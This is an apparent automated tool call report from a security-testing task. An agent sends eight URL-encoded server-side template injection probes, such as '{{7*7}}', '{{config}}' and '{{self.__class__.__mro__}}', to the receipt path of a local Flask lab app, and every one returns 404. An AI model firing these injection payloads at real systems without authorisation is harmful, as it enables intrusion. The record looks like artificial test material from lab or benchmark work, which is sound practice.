# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-2
- **Identifier**: ssti_url_encoded_receipt_probe
- **Call ID**: 3EKpP11E4xGIo0zS7jjrRagRivY

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32782
concurrent: 5
delay-seconds: 0
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.ahet3A.8OtDxQb7Q2JZcm7yaeotD7qCeG8'
https: auto
max-body-size: 8192
method: GET
paths: |-
    /order/%7B%7B7*7%7D%7D/receipt
    /order/%24%7B7*7%7D/receipt
    /order/%23%7B7*7%7D/receipt
    /order/%7B%7Bconfig%7D%7D/receipt
    /order/%7B%7Bself.__class__.__mro__%7D%7D/receipt
    /order/%3C%25%3D7*7%25%3E/receipt
    /order/%7B%7B7*'7'%7D%7D/receipt
    /order/%24%7B7*'7'%7D/receipt
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 8
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/8] /order/%7B%7B7*7%7D%7D/receipt -> Status: 404, Size: 207 bytes
[info] [5/8] /order/%7B%7Bself.__class__.__mro__%7D%7D/receipt -> Status: 404, Size: 207 bytes
[info] [3/8] /order/%23%7B7*7%7D/receipt -> Status: 404, Size: 207 bytes
[info] [4/8] /order/%7B%7Bconfig%7D%7D/receipt -> Status: 404, Size: 207 bytes
[info] [2/8] /order/%24%7B7*7%7D/receipt -> Status: 404, Size: 207 bytes
[info] [6/8] /order/%3C%25%3D7*7%25%3E/receipt -> Status: 404, Size: 207 bytes
[info] [7/8] /order/%7B%7B7*'7'%7D%7D/receipt -> Status: 404, Size: 207 bytes
[info] [8/8] /order/%24%7B7*'7'%7D/receipt -> Status: 404, Size: 207 bytes
[info] === Batch Request Summary ===
[info] Total: 8, Success: 8, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3397834607.txt
[info] === Batch HTTP Request Results ===
Total Requests: 8
Successful: 8
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /order/%7B%7B7*7%7D%7D/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:58:07 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #5 ---
Path: /order/%7B%7Bself.__class__.__mro__%7D%7D/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:58:07 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #3 ---
Path: /order/%23%7B7*7%7D/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:58:07 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #4 ---
Path: /order/%7B%7Bconfig%7D%7D/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:58:07 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #2 ---
Path: /order/%24%7B7*7%7D/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:58:07 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #6 ---
Path: /order/%3C%25%3D7*7%25%3E/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:58:07 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #7 ---
Path: /order/%7B%7B7*'7'%7D%7D/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:58:07 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #8 ---
Path: /order/%24%7B7*'7'%7D/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:58:07 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /order/%7B%7B7*7%7D%7D/receipt                     404      207       
[info] 5      /order/%7B%7Bself.__class__.__mro__%7D%7D/rec...   404      207       
[info] 3      /order/%23%7B7*7%7D/receipt                        404      207       
[info] 4      /order/%7B%7Bconfig%7D%7D/receipt                  404      207       
[info] 2      /order/%24%7B7*7%7D/receipt                        404      207       
[info] 6      /order/%3C%25%3D7*7%25%3E/receipt                  404      207       
[info] 7      /order/%7B%7B7*'7'%7D%7D/receipt                   404      207       
[info] 8      /order/%24%7B7*'7'%7D/receipt                      404      207       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
